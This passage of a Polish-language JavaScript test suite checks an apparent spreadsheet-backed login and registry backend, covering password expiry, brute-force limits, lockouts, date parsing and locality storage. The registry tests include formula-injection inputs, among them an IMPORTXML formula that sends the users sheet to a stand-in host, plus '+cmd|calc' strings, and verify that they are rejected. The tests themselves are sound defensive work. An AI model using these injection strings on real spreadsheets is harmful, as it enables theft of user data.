  ok('bez podpisu aplikacji (zapytanie spoza aplikacji) hasło też nie wychodzi, gdy podpis jest obowiązkowy', (() => { const S = swiezy({ podpisObowiazkowy: true }); const w = S.get('Ustawienia').w; w[1][1] = 'Tajne-Haslo-2026'; w[2][1] = '2099-12-31'; w[3][1] = 'odbiorca@firma.pl'; const r = S.post({ akcja: 'haslo_paczki', kod: '12345', klucz_czas: Math.floor(Date.now() / 1000) }, { bezPodpisu: true }); return r.status === 'blad' && !JSON.stringify(r).includes('Tajne-Haslo'); })());
  ok('konto z wygasłą sesją (kod 33333) → „wygasla”, bez hasła', (() => { const r = B.post({ akcja: 'haslo_paczki', kod: '33333' }, H); return r.status === 'wygasla' && !('haslo' in r); })());
  wpisz('haslo_paczki_wazne_do', '2020-01-01');
  ok('termin ważności hasła minął → „wygaslo” z datą, BEZ hasła (po terminie skrypt go nie wydaje)', (() => { const r = B.post({ akcja: 'haslo_paczki', kod: '12345' }, H); return r.status === 'wygaslo' && r.wazne_do === '2020-01-01' && !('haslo' in r) && !JSON.stringify(r).includes('Tajne-Haslo'); })());
  const dzisIso = (() => { const d = new Date(B.wywolaj('Date.now()')), p = n => String(n).padStart(2, '0'); return `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}`; })();
  wpisz('haslo_paczki_wazne_do', dzisIso);
  ok('ostatni dzień ważności to jeszcze dzień ważny (dziś włącznie)', B.post({ akcja: 'haslo_paczki', kod: '12345' }, H).status === 'ok', dzisIso);
  B.dalej(2 * 86400000);
  ok('dwa dni później to samo hasło jest już po terminie', B.post({ akcja: 'haslo_paczki', kod: '12345' }, H).status === 'wygaslo');
  wpisz('haslo_paczki', 'Nowe-Haslo-na-grudzien'); wpisz('haslo_paczki_wazne_do', '2099-01-31');
  ok('administrator wpisuje nowe hasło i nowy termin → od razu obowiązuje (bez zmian w aplikacji)', (() => { const r = B.post({ akcja: 'haslo_paczki', kod: '12345' }, H); return r.status === 'ok' && r.haslo === 'Nowe-Haslo-na-grudzien' && r.wazne_do === '2099-01-31'; })());
  wpisz('haslo_paczki_wazne_do', new Date('2099-03-05T00:00:00')); wpisz('haslo_paczki', 123456789);
  ok('arkusz zamienia wpisaną datę na datę, a numeryczne hasło na liczbę — obie postacie działają (data → RRRR-MM-DD, liczba → tekst)', (() => { const r = B.post({ akcja: 'haslo_paczki', kod: '12345' }, H); return r.status === 'ok' && r.haslo === '123456789' && r.wazne_do === '2099-03-05'; })());
  ok('nowa zakładka Ustawienia ma komórkę hasła w formacie tekstowym (zera wiodące i daty zostają tym, co wpisano)', ust().formaty['2,2'] === '@' && ust().formaty['3,2'] === undefined, JSON.stringify(ust().formaty));
  for (const [opis, v] of [['data', new B.ctx.Date('2027-01-15T00:00:00')], ['wartość logiczna', true], ['ułamek („1234,5678” w polskim arkuszu)', 1234.5678], ['liczba bez pełnej precyzji', 12345678901234567890]]) {
    wpisz('haslo_paczki', v); const r = B.post({ akcja: 'haslo_paczki', kod: '12345' }, H);
    ok(`komórka hasła z wartością innego typu (${opis}) → „brak”, hasło nie wychodzi`, r.status === 'brak' && !('haslo' in r), JSON.stringify(r));
  }
  ok('…a Log mówi administratorowi, co poprawić', B.get('Log').w.some(r => r[2] === 'haslo_paczki_blad' && /Zwykly tekst/.test(r[3])));
  wpisz('haslo_paczki', '   ');
  ok('samo odstępy w polu hasła = wysyłka wyłączona („brak”)', B.post({ akcja: 'haslo_paczki', kod: '12345' }, H).status === 'brak');
  ok('zakładka Ustawienia nie jest nadpisywana przez zapytania klienta (żadna akcja nie zapisuje tam danych od klienta)', ust().w.length === 6);
  ok('istniejąca zakładka „Ustawienia” bez wiersza adresu (ze starszej wersji skryptu) jest uzupełniona o ten wiersz przy następnym wywołaniu inicjalizuj()', (() => { const C = swiezy(); C.get('Ustawienia').w.splice(3, 1); C.wywolaj('inicjalizuj()'); return C.get('Ustawienia').w.length === 6 && C.get('Ustawienia').w.some(r => r[0] === 'adres_odbiorcy'); })());
  ok('…tak samo wiersz szyfru paczki (format_paczki) z domyślną wartością „klasyczny”', (() => { const C = swiezy(); const W = C.get('Ustawienia').w; W.splice(W.findIndex(x => x[0] === 'format_paczki'), 1); C.wywolaj('inicjalizuj()'); const r = C.get('Ustawienia').w.find(x => x[0] === 'format_paczki'); return C.get('Ustawienia').w.length === 6 && !!r && r[1] === 'klasyczny'; })());
}
/* ---- 9. podpis hasłem nie jest wyrocznią do zgadywania hasła bez limitu ---- */
{
  const B = swiezy(); let trafien = 0;
  B.get('Ustawienia').w[1][1] = 'Tajne-Haslo-2026'; B.get('Ustawienia').w[2][1] = '2099-12-31'; B.get('Ustawienia').w[3][1] = 'odbiorca@firma.pl';
  const wpisyLog = () => B.get('Log').getLastRow();
  for (let i = 0; i < 149; i++) if (B.post({ akcja: 'puls', kod: '12345' }, { haslo: 'kandydat' + i }).pelne) trafien++;
  ok('149 złych podpisów hasłem (np. karta ze starym hasłem pulsująca co 5 min przez dzień pracy) — dobry podpis dalej przechodzi', trafien === 0 && B.post({ akcja: 'puls', kod: '12345' }, { haslo: 'haslo123' }).pelne === true);
  const logPrzed = wpisyLog();
  for (let i = 0; i < 300; i++) B.post({ akcja: i % 2 ? 'puls' : 'haslo_paczki', kod: '12345' }, { haslo: 'kandydat-b' + i });
  const p = B.post({ akcja: 'puls', kod: '12345' }, { haslo: 'haslo123' });
  ok('po przekroczeniu limitu złych podpisów nawet trafione hasło nie daje „pelne” (wyrocznia zamknięta)', p.pelne === false && p.imie === '' && p.status === 'ok', JSON.stringify(p));
  ok('…haslo_paczki też odmawia (hasło paczki nie wychodzi)', (() => { const r = B.post({ akcja: 'haslo_paczki', kod: '12345' }, { haslo: 'haslo123' }); return r.status === 'odmowa' && !('haslo' in r); })());
  ok('…a sesja nie dopisuje wpisu', (() => { const n = B.get('Sesje').getLastRow(); B.post({ akcja: 'sesja', kod: '12345', rodzaj: 'logowanie' }, { haslo: 'haslo123' }); return B.get('Sesje').getLastRow() === n; })());
  ok('zablokowanie podpisów hasłem zostawia JEDEN wpis w Log', B.get('Log').w.slice(1).filter(r => r[2] === 'podpis_hasla' && /ZABLOKOWANY/.test(r[3])).length === 1 && wpisyLog() > logPrzed);
  ok('limit dotyczy tylko tego kodu (inne konto pulsuje w pełni)', B.post({ akcja: 'puls', kod: '33333' }, { haslo: 'haslo123' }).pelne === true);
  ok('złe podpisy hasłem nie blokują logowania (osobny licznik)', B.post({ akcja: 'logowanie', kod: '12345', haslo: 'haslo123' }).status === 'ok');
  ok('udane logowanie hasłem zdejmuje blokadę podpisów', B.post({ akcja: 'puls', kod: '12345' }, { haslo: 'haslo123' }).pelne === true && B.post({ akcja: 'haslo_paczki', kod: '12345' }, { haslo: 'haslo123' }).status === 'ok');
  const C = swiezy();
  for (let i = 0; i < 80; i++) C.post({ akcja: 'puls', kod: '12345' });
  ok('puls bez podpisu hasłem (stary program) nie zużywa limitu', C.post({ akcja: 'puls', kod: '12345' }, { haslo: 'haslo123' }).pelne === true);
  for (let i = 0; i < 160; i++) C.post({ akcja: 'puls', kod: '12345' }, { haslo: 'zle' + i });
  C.dalej(6 * 3600 * 1000 + 1000);
  ok('po 6 godzinach (koniec okna) dobry podpis znów przechodzi bez logowania', C.post({ akcja: 'puls', kod: '12345' }, { haslo: 'haslo123' }).pelne === true);
}
/* ---- 10. limit resetu hasła: okno stałe, licznik łączny tylko z nieudanych prób ---- */
{
  const B = swiezy(); const R = (kod, telefon) => B.post({ akcja: 'reset_hasla', kod, telefon });
  for (let i = 0; i < 31; i++) R(String(20000 + i), '600000000');
  ok('31 resetów z wymyślonych kodów wyczerpuje limit łączny (ochrona przed przeszukiwaniem kodów znanym numerem)', /Za duzo prob/.test(R('12345', '600100200').opis || ''));
  for (let h = 0; h < 5; h++) { B.dalej(59 * 60 * 1000); R('2' + String(1000 + h), '600000000'); }
  ok('pojedyncze zapytanie co 59 minut nie przedłuża blokady w nieskończoność (okno stałe) — reset prawdziwego konta działa', R('12345', '600100200').status === 'ok');
  const C = swiezy(); const RC = (kod, telefon) => C.post({ akcja: 'reset_hasla', kod, telefon });
  const zle = []; for (let i = 0; i < 5; i++) zle.push(RC('12345', '600000000').status);
  ok('5 prób na kod na godzinę, szósta odrzucona (także z dobrym telefonem)', zle.every(s => s === 'blad') && /Za duzo prob/.test(RC('12345', '600100200').opis || ''));
  for (let i = 0; i < 20; i++) { C.dalej(60 * 1000); RC('12345', '600000000'); }
  C.dalej(41 * 60 * 1000);
  ok('odrzucone próby nie są doliczane: godzinę po pierwszej próbie reset znów działa, mimo ponawiania', RC('12345', '600100200').status === 'ok');
  ok('zalew jednego kodu nie odbiera resetu innym kontom', (() => { const D = swiezy(); for (let i = 0; i < 40; i++) D.post({ akcja: 'reset_hasla', kod: '12345', telefon: '600000000' }); return D.post({ akcja: 'reset_hasla', kod: '33333', telefon: '700800900' }).status === 'ok'; })());
  ok('udane resety nie zużywają limitu łącznego', (() => { const E = swiezy(); for (let i = 0; i < 29; i++) E.post({ akcja: 'reset_hasla', kod: String(30000 + i), telefon: '1' });
    const a = E.post({ akcja: 'reset_hasla', kod: '12345', telefon: '600100200' }).status, b = E.post({ akcja: 'reset_hasla', kod: '33333', telefon: '700800900' }).status;
    E.post({ akcja: 'reset_hasla', kod: '30099', telefon: '1' }); return a === 'ok' && b === 'ok' && /Za duzo prob/.test(E.post({ akcja: 'reset_hasla', kod: '22222', telefon: '501502503' }).opis || ''); })());
}
/* ---- 11. administrator zdejmuje blokady funkcją odblokujKonta (uruchamianą ręcznie w edytorze) ---- */
{
  const B = swiezy();
  for (let i = 0; i < 9; i++) B.post({ akcja: 'logowanie', kod: '12345', haslo: 'zle' + i });
  for (let i = 0; i < 151; i++) B.post({ akcja: 'puls', kod: '33333' }, { haslo: 'zle' + i });
  for (let i = 0; i < 31; i++) B.post({ akcja: 'reset_hasla', kod: String(20000 + i), telefon: '1' });
  const przed = [B.post({ akcja: 'logowanie', kod: '12345', haslo: 'haslo123' }).status, B.post({ akcja: 'puls', kod: '33333' }, { haslo: 'haslo123' }).pelne];
  B.wywolaj('odblokujKonta()');
  ok('odblokujKonta() zdejmuje blokadę logowania, podpisów hasłem i resetu', przed[0] === 'blad' && przed[1] === false
    && B.post({ akcja: 'logowanie', kod: '12345', haslo: 'haslo123' }).status === 'ok' && B.post({ akcja: 'puls', kod: '33333' }, { haslo: 'haslo123' }).pelne === true
    && B.post({ akcja: 'reset_hasla', kod: '22222', telefon: '501502503' }).status === 'ok', JSON.stringify(przed));
  ok('odblokowanie zostawia ślad w Log', B.get('Log').w.some(r => r[2] === 'odblokowanie'));
  ok('odblokujKonta nie jest akcją dostępną przez adres /exec', B.post({ akcja: 'odblokujKonta', kod: '12345' }).opis === 'Nieznana akcja');
}
/* ---- 12. brak blokady skryptu (kolejka > 20 s) = odmowa, a nie praca bez blokady ---- */
{
  const B = swiezy(); B.blokada.zajety = true; const zw = B.blokada.zwolnien;
  const odp = [B.post({ akcja: 'logowanie', kod: '12345', haslo: 'zle' }), B.post({ akcja: 'puls', kod: '12345', dokumenty: 5 }, { haslo: 'haslo123' })];
  ok('bez blokady skryptu zapytanie dostaje „Serwer zajety” i nic nie zmienia (ani licznika prób, ani statystyk)', odp.every(o => o.status === 'blad' && /zajety/.test(o.opis))
    && B.get('Uzytkownicy').w[1][8] === '' && B.wywolaj('_licznik("lg:k:12345", 900, false)') === 0, JSON.stringify(odp[0]));
  ok('…i nie zwalnia cudzej blokady', B.blokada.zwolnien === zw);
  B.blokada.zajety = false;
  ok('gdy blokada wolna, wszystko działa jak dotąd', B.post({ akcja: 'logowanie', kod: '12345', haslo: 'haslo123' }).status === 'ok' && B.blokada.zwolnien === zw + 1);
}
/* ---- 13. bramka WYMAGANA_WERSJA odcina stare programy, ale nie aplikację web (stały numer silnika 3.24.0 + klient: "web") ---- */
{
  const B = swiezy({ ustaw: "WYMAGANA_WERSJA = '3.25.0';" }); const W = { klient: 'web', wersja: '3.24.0' };
  B.get('Ustawienia').w[1][1] = 'Tajne-Haslo-2026'; B.get('Ustawienia').w[2][1] = '2099-12-31'; B.get('Ustawienia').w[3][1] = 'odbiorca@firma.pl';
  ok('program starszy niż WYMAGANA_WERSJA jest odcinany', /nie jest juz obslugiwana/.test(B.post({ akcja: 'logowanie', kod: '12345', haslo: 'haslo123', wersja: '3.24.0', zrodlo: 'program' }).opis || ''));
  ok('program w wymaganej wersji wchodzi', B.post({ akcja: 'logowanie', kod: '12345', haslo: 'haslo123', wersja: '3.25.1', zrodlo: 'program' }).status === 'ok');
  const web = [B.post({ akcja: 'logowanie', kod: '12345', haslo: 'haslo123', zrodlo: 'www', ...W }), B.post({ akcja: 'puls', kod: '12345', system: 'Web', ...W }, { haslo: 'haslo123' }), B.post({ akcja: 'haslo_paczki', kod: '12345', ...W }, { haslo: 'haslo123' }),
    B.post({ akcja: 'zmien_haslo', kod: '12345', stare_haslo: 'haslo123', nowe_haslo: 'nowehaslo1', ...W }), B.post({ akcja: 'reset_hasla', kod: '33333', telefon: '700800900', ...W })];
  ok('aplikacja web (klient: "web") działa przy włączonej bramce: logowanie, puls, hasło paczki, zmiana i reset hasła', web.every(o => o.status === 'ok') && web[1].pelne === true, JSON.stringify(web.map(o => o.status + ':' + (o.opis || ''))));
  ok('kolumna „Wersja” odróżnia aplikację web od programu (web 3.24.0 zamiast 3.24.0)', B.get('Uzytkownicy').w[1][5] === 'web 3.24.0', B.get('Uzytkownicy').w[1][5]);
  B.post({ akcja: 'puls', kod: '12345', system: 'Windows', wersja: '3.25.1' }, { haslo: 'nowehaslo1' });
  ok('program zapisuje swoją wersję bez dopisku', B.get('Uzytkownicy').w[1][5] === '3.25.1', B.get('Uzytkownicy').w[1][5]);
}
/* ---- 14. daty wpisane jako tekst (komórka tekstowa, arkusz z innymi ustawieniami regionalnymi) ---- */
{
  const B = swiezy(); const H = { haslo: 'haslo123' }; const uz = B.get('Uzytkownicy').w[1];
  const U = B.get('Ustawienia').w; U[1][1] = 'Tajne-Haslo-2026'; U[3][1] = 'odbiorca@firma.pl';
  const puls = wazne => { uz[3] = wazne; return B.post({ akcja: 'puls', kod: '12345' }, H); };
  const pl = [puls('31.12.2099'), puls('12.01.2099'), puls('5.3.2099'), puls('2099-12-31'), puls(' 2099-03-05 ')];
  ok('„Ważne do” jako tekst DD.MM.RRRR i RRRR-MM-DD czytane wprost (dzień przed miesiącem), bez błędu serwera', pl.map(o => o.status + ' ' + o.wazne_do).join() === 'ok 2099-12-31,ok 2099-01-12,ok 2099-03-05,ok 2099-12-31,ok 2099-03-05', JSON.stringify(pl.map(o => [o.status, o.wazne_do, o.opis])));
  const zle = [puls('31.02.2099'), puls('do odwolania'), puls(46000)];
  ok('nieczytelna data (31.02, zwykły tekst, liczba) = jak pusta: „wygasla”, bez daty i bez błędu serwera', zle.every(o => o.status === 'wygasla' && o.wazne_do === ''), JSON.stringify(zle.map(o => [o.status, o.wazne_do, o.opis])));
  ok('…i zostawia w Log wpis z treścią komórki', B.get('Log').w.some(r => r[2] === 'nieczytelna_data' && /31\.02\.2099/.test(r[3])));
  uz[3] = '31.12.2099';
  const hp = d => { U[2][1] = d; return B.post({ akcja: 'haslo_paczki', kod: '12345' }, H); };
  const h1 = hp('12.01.2099'), h2 = hp('31.12.2099'), h3 = hp('2099-02-30');
  ok('termin hasła paczki DD.MM.RRRR: 12.01.2099 to 12 stycznia (nie 1 grudnia), konto z „Ważne do” jako tekst dostaje hasło', h1.status === 'ok' && h1.wazne_do === '2099-01-12' && h2.wazne_do === '2099-12-31', JSON.stringify([h1, h2]));
  ok('nieczytelny termin hasła paczki → „brak” (hasło nie wychodzi) i wpis w Log', h3.status === 'brak' && !('haslo' in h3) && B.get('Log').w.some(r => r[2] === 'nieczytelna_data' && /haslo_paczki_wazne_do/.test(r[3])), JSON.stringify(h3));
}
/* ---- 15. hasło z odstępem na brzegu: serwer przycina, więc klucz podpisu to skrót PRZYCIĘTEGO hasła (web: dostep.js postacHasla) ---- */
{
  const B = swiezy();
  B.post({ akcja: 'zmien_haslo', kod: '22222', stare_haslo: '501502503', nowe_haslo: 'Haslo123 ' });
  ok('hasło ustawione ze spacją na końcu: logowanie z tą spacją przechodzi', B.post({ akcja: 'logowanie', kod: '22222', haslo: 'Haslo123 ' }).status === 'ok');
  ok('…puls z kluczem z hasła przyciętego (tak liczy aplikacja web) oddaje komplet, z kluczem z surowego tekstu — nie', B.post({ akcja: 'puls', kod: '22222' }, { hashKlucza: B.hash('22222', 'Haslo123') }).pelne === true
    && B.post({ akcja: 'puls', kod: '22222' }, { hashKlucza: B.hash('22222', 'Haslo123 ') }).pelne === false);
}
/* ---- 16. rejestr miejscowości: każdy użytkownik ma własną trasę (akcja „miejscowosci”) ---- */
{
  const B = swiezy(); const H1 = { haslo: 'haslo123' };
  B.post({ akcja: 'zmien_haslo', kod: '22222', stare_haslo: '501502503', nowe_haslo: 'drugie-haslo9' }); const H2 = { haslo: 'drugie-haslo9' };
  const mies = new B.ctx.Date(B.wywolaj('Date.now()')); const M = `${mies.getFullYear()}${String(mies.getMonth() + 1).padStart(2, '0')}`;
  const poj = (kodu, o, op = 'pobierz', extra = {}) => B.post({ akcja: 'miejscowosci', kod: kodu, miesiac: M, op, ...extra }, o);
  ok('pusty rejestr: pobranie daje pusty zbiór i 0 osób', (() => { const r = poj('12345', H1); return r.status === 'ok' && Object.keys(r.zajete).length === 0 && r.osob === 0; })());
  ok('zapis pierwszej osoby: przyjęty, w arkuszu jeden wiersz (miesiąc, kod, imię, liczba, lista)', (() => { const r = poj('12345', H1, 'zapisz', { miejscowosci: ['Kielce', 'Radom', 'Kędzierzyn-Koźle', 'Radom'] }); const s = B.get('Miejscowosci'); return r.status === 'ok' && r.zapisano === 3 && s.w.length === 2 && String(s.w[1][1]) === '12345' && s.w[1][4] === 'Kielce|Radom|Kędzierzyn-Koźle'; })());
  ok('druga osoba widzi miejscowości pierwszej (licznik 1), a pierwsza własnych nie widzi (własny wpis się nie liczy)', (() => { const r2 = poj('22222', H2); const r1 = poj('12345', H1); return r2.zajete.Kielce === 1 && r2.zajete.Radom === 1 && r2.osob === 1 && Object.keys(r1.zajete).length === 0 && r1.osob === 0; })());
  ok('druga osoba zapisuje swoje (jedna wspólna): trzecie konto widzi licznik 2 dla wspólnej i 1 dla pozostałych', (() => { poj('22222', H2, 'zapisz', { miejscowosci: ['Radom', 'Lublin'] }); B.dodajUzytkownika('44444', 'Piotr Trzeci', 'lubelskie', '2099-12-31', '', 'trzecie-haslo9'); const r = poj('44444', { haslo: 'trzecie-haslo9' }); return r.osob === 2 && r.zajete.Radom === 2 && r.zajete.Kielce === 1 && r.zajete.Lublin === 1 && r.zajete['Kędzierzyn-Koźle'] === 1; })());
  ok('trzecie (wygasłe) konto nie korzysta z rejestru', poj('33333', H1).status === 'wygasla');
  ok('ponowny zapis tej samej osoby ZASTĘPUJE wpis (generowanie od nowa nie zużywa puli): nadal 2 wiersze danych', (() => { poj('12345', H1, 'zapisz', { miejscowosci: ['Zamość'] }); const s = B.get('Miejscowosci'); return s.w.length === 3 && s.w.find(r => String(r[1]) === '12345')[4] === 'Zamość'; })());
  ok('po zastąpieniu poprzednie miejscowości pierwszej osoby wróciły do puli, a nowa jest zajęta', (() => { const r = poj('22222', H2); return !('Kielce' in r.zajete) && r.zajete['Zamość'] === 1; })());
  ok('„zwolnij” usuwa wpis i oddaje miejscowości; powtórne zwolnienie nic nie psuje', (() => { const a = poj('12345', H1, 'zwolnij'), b2 = poj('12345', H1, 'zwolnij'); const r = poj('22222', H2); return a.status === 'ok' && b2.status === 'ok' && Object.keys(r.zajete).length === 0 && B.get('Miejscowosci').w.length === 2; })());
  const jeden = (nazwa, d, o) => { const r = B.post(d, o); ok(nazwa, r.status === 'odmowa' && !('zajete' in r), JSON.stringify(r)); };
  jeden('odmowa: sam kod bez podpisu hasłem', { akcja: 'miejscowosci', kod: '12345', miesiac: M, op: 'pobierz' }, {});
  jeden('odmowa: zły podpis hasłem', { akcja: 'miejscowosci', kod: '12345', miesiac: M, op: 'pobierz' }, { haslo: 'zle-haslo' });
  jeden('odmowa: cudze hasło (drugie konto podpisuje kod pierwszego)', { akcja: 'miejscowosci', kod: '12345', miesiac: M, op: 'zapisz', miejscowosci: ['Lublin'] }, H2);
  jeden('odmowa: nieznany kod', { akcja: 'miejscowosci', kod: '99999', miesiac: M, op: 'pobierz' }, H1);
  jeden('odmowa: kod ze śmieciami', { akcja: 'miejscowosci', kod: '12x45', miesiac: M, op: 'pobierz' }, H1);
  const zle = [['miesiąc spoza zakresu', { miesiac: '190001' }], ['miesiąc to nie liczba', { miesiac: 'wrzesien' }], ['brak miesiąca', { miesiac: '' }], ['nieznana operacja', { op: 'skasuj_wszystko' }]];
  for (const [opis, extra] of zle) { const r = B.post({ akcja: 'miejscowosci', kod: '12345', miesiac: M, op: 'pobierz', ...extra }, H1); ok(`błąd zamiast zapisu: ${opis}`, r.status === 'blad', JSON.stringify(r)); }
  const F2 = '=IMPORTXML("https://zly.example/?"&JOIN(",";Uzytkownicy!A:N);"//a")';
  for (const [opis, lista] of [['formuła w nazwie', [F2]], ['nazwa zaczynająca się od =', ['=1+1']], ['nazwa od plusa', ['+cmd|calc']], ['nazwa od małpy', ['@SUM(1)']], ['nazwa od cyfry', ['1234']], ['pusta nazwa', ['']], ['za długa nazwa', ['A'.repeat(41)]], ['obiekt zamiast tekstu', [{ a: 1 }]]]) {
    const r = poj('12345', H1, 'zapisz', { miejscowosci: lista }); ok(`nazwa nieprawidłowa jest pominięta, nic nie zapisane: ${opis}`, r.status === 'ok' && r.zapisano === 0 && r.pominieto === 1, JSON.stringify(r).slice(0, 90));
  }
  for (const [opis, lista] of [['nie tablica', 'Kielce'], ['za dużo miejscowości', Array.from({ length: 251 }, (_, i) => 'Miasto' + String.fromCharCode(65 + (i % 26)) + String.fromCharCode(65 + Math.floor(i / 26)))]]) {
    const r = poj('12345', H1, 'zapisz', { miejscowosci: lista }); ok(`zapis odrzucony (błąd strukturalny): ${opis}`, r.status === 'blad', JSON.stringify(r).slice(0, 80));
  }
  ok('po odrzuconych zapisach w arkuszu nie ma ani śladu formuły ani nowych wierszy', B.formuly().length === 0 && B.get('Miejscowosci').w.length === 2, JSON.stringify(B.formuly()));
  ok('nazwy z nawiasami z bazy silnika („Józefów (otwocki)”, „Wierzbica (radomska)”, „Zakrzew (lubelski)”) przechodzą — dawniej jedna taka nazwa odrzucała cały zapis rejestru i zakładka zostawała pusta', (() => { const r = poj('22222', H2, 'zapisz', { miejscowosci: ['Józefów (otwocki)', 'Wierzbica (radomska)', 'Zakrzew (lubelski)', 'Otwock'] }); const w = B.get('Miejscowosci').w.find(x => x[1] === '22222'); return r.status === 'ok' && r.zapisano === 4 && r.pominieto === 0 && !!w && /Józefów \(otwocki\)/.test(w[4]); })());
  ok('jedna nieprawidłowa nazwa w liście NIE zeruje reszty: zapisane dobre nazwy, pominięta tylko zła, w arkuszu nie ma formuły, w „Log” widać liczbę pominiętych', (() => { const r = poj('12345', H1, 'zapisz', { miejscowosci: ['Radom', '=1+1', 'Kielce', '@SUM(1)'] }); const w = B.get('Miejscowosci').w.find(x => x[1] === '12345'); return r.status === 'ok' && r.zapisano === 2 && r.pominieto === 2 && !!w && w[4] === 'Radom|Kielce' && B.formuly().length === 0 && B.get('Log').w.some(x => x[2] === 'miejscowosci' && /pominieto nieprawidlowych: 2/.test(String(x[3]))); })());
  ok('nazwy z polskimi znakami, spacją, kropką i apostrofem przechodzą', (() => { const r = poj('12345', H1, 'zapisz', { miejscowosci: ['Łódź', 'Ząbki', 'Nowy Dwór Mazowiecki', 'Jastrzębie-Zdrój', "O'Brien", 'Św. Katarzyna'] }); return r.status === 'ok' && r.zapisano === 6; })());
  ok('dokładnie 250 miejscowości jest jeszcze dozwolone', (() => { const l = Array.from({ length: 250 }, (_, i) => 'Wies' + String.fromCharCode(65 + (i % 26)) + String.fromCharCode(65 + Math.floor(i / 26))); return poj('22222', H2, 'zapisz', { miejscowosci: l }).zapisano === 250; })());
  ok('bez podpisu aplikacji rejestr też nie odpowiada, gdy podpis jest obowiązkowy', (() => { const S = swiezy({ podpisObowiazkowy: true }); const r = S.post({ akcja: 'miejscowosci', kod: '12345', miesiac: M, op: 'pobierz' }, { bezPodpisu: true }); return r.opis === 'odmowa' && !('zajete' in r); })());
  ok('wpisy w Log: zapis zostawia ślad (kto, miesiąc, ile)', B.get('Log').w.some(r => r[1] === '12345' && r[2] === 'miejscowosci' && new RegExp(M).test(r[3])));
  ok('PESEL ani adres nie trafiają do rejestru: w arkuszu tylko miesiąc, kod, imię, liczba, lista, czas', B.get('Miejscowosci').w[0].join() === 'Miesiac,Kod,Imie i nazwisko,Liczba,Miejscowosci,Zapisano');
  // przycinanie: arkusz urósł ponad limit wierszy → przy zapisie znikają wpisy sprzed 14 miesięcy, świeże zostają
  { const S = swiezy(); const sh = S.get('Miejscowosci') || S.wywolaj('SpreadsheetApp.getActiveSpreadsheet().getSheetByName("Miejscowosci")');
    const stary = (mies.getFullYear() - 2) * 100 + 5; const swiezyMies = Number(M);
    for (let i = 0; i < 4000; i++) sh.appendRow([i < 3990 ? stary : swiezyMies, String(40000 + i), 'x', 1, 'Kielce', new Date()]);
    S.post({ akcja: 'miejscowosci', kod: '12345', miesiac: M, op: 'zapisz', miejscowosci: ['Radom'] }, { haslo: 'haslo123' });
    ok('przycinanie: stare miesiące (sprzed 14) znikają, świeże i nowy wpis zostają', sh.w.length === 1 + 10 + 1 && sh.w.every((r, i) => i === 0 || Number(r[0]) >= Number(M) - 100), String(sh.w.length)); }
}
/* ---- 17. drogi z Google Maps (akcja „droga”): dokładny odcinek z adresu zamieszkania ---- */
{
  const B = swiezy(); const H1 = { haslo: 'haslo123' };
  const dr = (pary, o = H1, kodu = '12345') => B.post({ akcja: 'droga', kod: kodu, pary }, o);
  const RADOM = [51.4027, 21.1471], KIELCE = [50.8661, 20.6286], LUBLIN = [51.2465, 22.5684], PULAWY = [51.4166, 21.9697];
  const prosta = (a, b) => { const p = Math.PI / 180; return 6371 * Math.hypot((b[1] - a[1]) * p * Math.cos((a[0] + b[0]) * p / 2), (b[0] - a[0]) * p); };
  const r1 = dr([[...RADOM, ...KIELCE], [...RADOM, ...LUBLIN], [...RADOM, ...PULAWY]]);
  ok('trzy odcinki: wynik ze wszystkich (km z usługi Maps, minuty), bez „limit”', r1.status === 'ok' && r1.limit === false && r1.wyniki.length === 3 && r1.wyniki.every(x => x && x.km > 0 && x.min > 0) && B.maps.wywolania === 3, JSON.stringify(r1).slice(0, 160));
  ok('km zgadzają się z usługą (linia prosta × 1,25, zaokrąglone do 0,1 km)', Math.abs(r1.wyniki[0].km - prosta(RADOM, KIELCE) * 1.25) < 0.06, String(r1.wyniki[0].km));
  const przed = B.maps.wywolania; const r2 = dr([[...KIELCE, ...RADOM], [...RADOM, ...LUBLIN]]);
  ok('ta sama para (także w odwrotnym kierunku) wraca z pamięci skryptu — usługa Maps nie jest pytana drugi raz', B.maps.wywolania === przed && r2.wyniki[0].km === r1.wyniki[0].km && r2.wyniki[1].km === r1.wyniki[1].km);
  const z0 = B.blokada.zwolnien; B.maps.zwolnieniaPrzyWywolaniu.length = 0; const w0 = B.maps.wywolania;
  dr([[...PULAWY, ...LUBLIN]]);
  ok('blokada jest zwolniona PRZED zapytaniem do Google (logowanie innych nie czeka na Maps) i tylko raz', B.maps.wywolania === w0 + 1 && B.maps.zwolnieniaPrzyWywolaniu[0] === z0 + 1 && B.blokada.zwolnien === z0 + 1, `${B.maps.zwolnieniaPrzyWywolaniu[0]} / ${z0} / ${B.blokada.zwolnien}`);
  const odm = [['sam kod, bez podpisu hasłem', {}, '12345'], ['zły podpis hasłem', { haslo: 'zle-haslo' }, '12345'], ['nieznany kod', H1, '99999'], ['cudze hasło', { haslo: 'haslo123' }, '22222']];
  const wMaps = B.maps.wywolania;
  for (const [opis, o, kodu] of odm) { const r = dr([[...RADOM, ...KIELCE]], o, kodu); ok(`odmowa bez wyników: ${opis}`, r.status === 'odmowa' && !('wyniki' in r), JSON.stringify(r)); }
  ok('konto wygasłe (33333) dostaje „wygasla”, a Google nie jest pytany', dr([[...RADOM, ...KIELCE]], H1, '33333').status === 'wygasla' && B.maps.wywolania === wMaps);
  const zle = [['poza Polską (Berlin)', [[52.52, 13.405, ...RADOM]]], ['poza Polską (Wiedeń)', [[...RADOM, 48.2082, 16.3738]]], ['odcinek za długi (Gdańsk–Zakopane)', [[54.352, 18.6466, 49.2992, 19.9496]]], ['pusta lista', []], ['para nie jest czwórką liczb', [[1, 2, 3]]],
    ['współrzędne jako napisy', [['51.4', '21.1', '50.8', '20.6']]], ['NaN', [[NaN, 21.1, ...KIELCE]]], ['za dużo par (61)', Array.from({ length: 61 }, () => [...RADOM, ...KIELCE])], ['nie tablica', 'Radom-Kielce']];
  for (const [opis, pary] of zle) { const r = dr(pary); ok(`błąd zamiast zapytania do Google: ${opis}`, r.status === 'blad' && B.maps.wywolania === wMaps, JSON.stringify(r).slice(0, 90)); }
  ok('współrzędne nie trafiają do arkusza ani do dziennika (tylko liczba par)', !JSON.stringify([...B.zak.values()].map(z => z.w)).match(/51\.40|21\.14|50\.86|20\.62|22\.56/) && B.get('Log').w.some(r => r[2] === 'droga' && /par/.test(r[3])));
  { const S = swiezy(); S.maps.odpowiedz = (a, b) => ({ status: 'OK', routes: [{ legs: [{ distance: { value: prosta(a, b) * 6000 }, duration: { value: 3600 } }] }] });
